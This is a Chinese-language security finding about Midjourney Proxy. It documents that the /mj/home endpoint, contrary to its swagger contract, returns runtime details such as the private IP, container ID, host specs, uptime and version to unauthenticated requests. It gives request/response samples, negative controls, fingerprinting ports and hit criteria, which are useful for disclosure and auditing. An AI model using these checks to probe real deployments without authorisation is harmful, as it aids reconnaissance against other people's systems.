# Midjourney Proxy · /mj/home 零鉴权运行态泄露（契约-实现偏离）

## 0. 前置
- 目标为 Midjourney Proxy（trueai-org/midjourney-proxy），ASP.NET Core / Kestrel / .NET，Docker 部署
- 常见端口 8086 / 8004 / 7860；指纹响应头 `Server: Kestrel`
- 零账号 / 零 Cookie / 零 Authorization；只读 GET
- **必须 `curl --noproxy '*'` 直连**，走 mitm 代理会 502 或改写 content-length

## 1. 先立契约（这是本条的说服力核心）

```
GET /swagger/v1/swagger.json HTTP/1.1
Host: <ip>:<port>
```
```
HTTP/1.1 200
Content-Type: application/json;charset=utf-8

{"openapi":"3.0.1","info":{"title":"Midjourney API","version":"v1"},
 "paths":{ ... 121 条 ... },
 "components":{"securitySchemes":{"ApiKey":{"type":"apiKey","in":"header","name":"Authorization"}}},
 "security":[{"ApiKey":[]}]}
```
- 121 条 path / **126 个操作**
- 全局 `security: [{"ApiKey":[]}]`（apiKey in header, name=Authorization）
- **逐操作扫描：显式声明 `security: []` 的操作数 = 0**
  → 契约层面：全部 `/mj/*` 与 `/mj/admin/*` 都需要 Authorization

## 2. 主证据：契约声明需鉴权的操作，匿名直接 200

```
GET /mj/home HTTP/1.1
Host: <ip>:<port>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 Safari/537.36
（不带 Authorization）
```
```
HTTP/1.1 200
Content-Type: application/json; charset=utf-8
Content-Length: 1535

{"data":{
  "isRegister":false,"isGuest":false,"isDemoMode":false,
  "version":"v12.2.2",
  "todayDraw":0,"yesterdayDraw":0,"totalDraw":0,
  "privateIp":"172.23.0.2",
  "systemInfo":{
    "programStartTime":"...","programUptime":"22 Minute",
    "cpuCores":16,"operatingSystem":"linux","architecture":"x64",
    "hostname":"25203ed9fbf2",
    "serverStartTime":"2026-10-23 08:19:49","serverUptime":"21 Days",
    "totalMemory":"128537MB","freeMemory":"121203MB","availableMemory":"326MB",
    "systemPlatform":"docker","processCount":1,
    "programDirectory":"/app","isDocker":true
  },
  "todayWarningCount":36,"todayErrorCount":1,
  "nodes":[],"runtimeOverview":{...}
},"success":true}
```

泄露面：
| 字段 | 情报价值 |
|---|---|
| `privateIp: 172.23.0.2` | Docker 默认 bridge 段，判断编排与横向可达性 |
| `hostname: 25203ed9fbf2` | 12 位 hex = 容器 ID 前缀，可对镜像/编排溯源 |
| `systemPlatform: docker` / `isDocker: true` / `programDirectory: /app` | 部署形态与落盘路径 |
| `cpuCores:16` / `totalMemory:128537MB` / `availableMemory:326MB` | 主机规格 + 内存压力（可用仅 326MB，可作为负载侧信道） |
| `serverUptime: 21 Days` / `serverStartTime` | 补丁窗口与重启史推断 |
| `todayWarningCount:36` / `todayErrorCount:1` | 运维健康度 |
| `version: v12.2.2` | 定向历史漏洞 |

未含账号、密钥、任务内容 —— 所以定 medium 而不是 high。

## 3. 阴性对照（必做，否则会被判为「整站放行」的误报）

```
GET /mj/task/list            → 401 / 29B   "Authorization header missing."
GET /mj/task/1/fetch         → 401 / 29B   同上
GET /mj/profile/1/fetch      → 401 / 29B   同上
GET /mj-fast/mj/task/1/fetch → 401 / 29B   同上
GET /mj/admin/setting 等 8 条 → 401 / 15B  "账号无权限"
GET /mj/admin/current        → 403        problem+json
GET /api/mj/home             → 401 / 29B   "Authorization header missing."
```
→ `/mj/admin/*` 在「API key 存在性」之后还有一层账号权限判定，确实比 `/mj/home` 更严。
→ 结论只能是：**`/mj/home` 单点漏挂**。

## 4. 排除缓存 / SPA 回落

```
GET /mj/home/ → 200 / 1535B（与 /mj/home 同字节）
GET /mj/Home  → 200 / 1535B（同上）
```
→ 路由裸注册，大小写与尾斜杠都不影响；返回体是 JSON 而非 HTML index，排除前端回落。

附带同类轻微偏离：`/Health` 在契约里声明需 ApiKey，实测匿名 200（回 machineName / processId）。

## 5. 判据
- **命中**：`/mj/home` → 200 + `application/json`，body 含 `version` / `privateIp` / `systemInfo`
- **不成立**：返回 401 且与 `/mj/task/list` 同形（29B「Authorization header missing.」）
- 200 但 HTML → 不是真接口，是 SPA 回落页，别当命中

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 401 / 29B | 目标已修，或前面挂了统一鉴权网关 |
| 404 | 自带前端未启用，试 `/mj/`、`/` |
| 200 + HTML | SPA 回落，检查 Content-Type |
| 502 / 000 / TLS EOF | 走了代理，加 `--noproxy '*'` |

## 7. 双实例记录
- v12.1.7.0（2026-11-12）：同端点匿名 200，泄露 v12.1.7.0 / 172.23.0.2 / hostname / /app
- v12.2.2（2026-11-13）：本次，泄露面扩展到 CPU/内存/运行时长/告警计数，且补齐了 swagger 契约-实现偏离论证
→ 该缺陷跨版本存在，不是单版本偶发。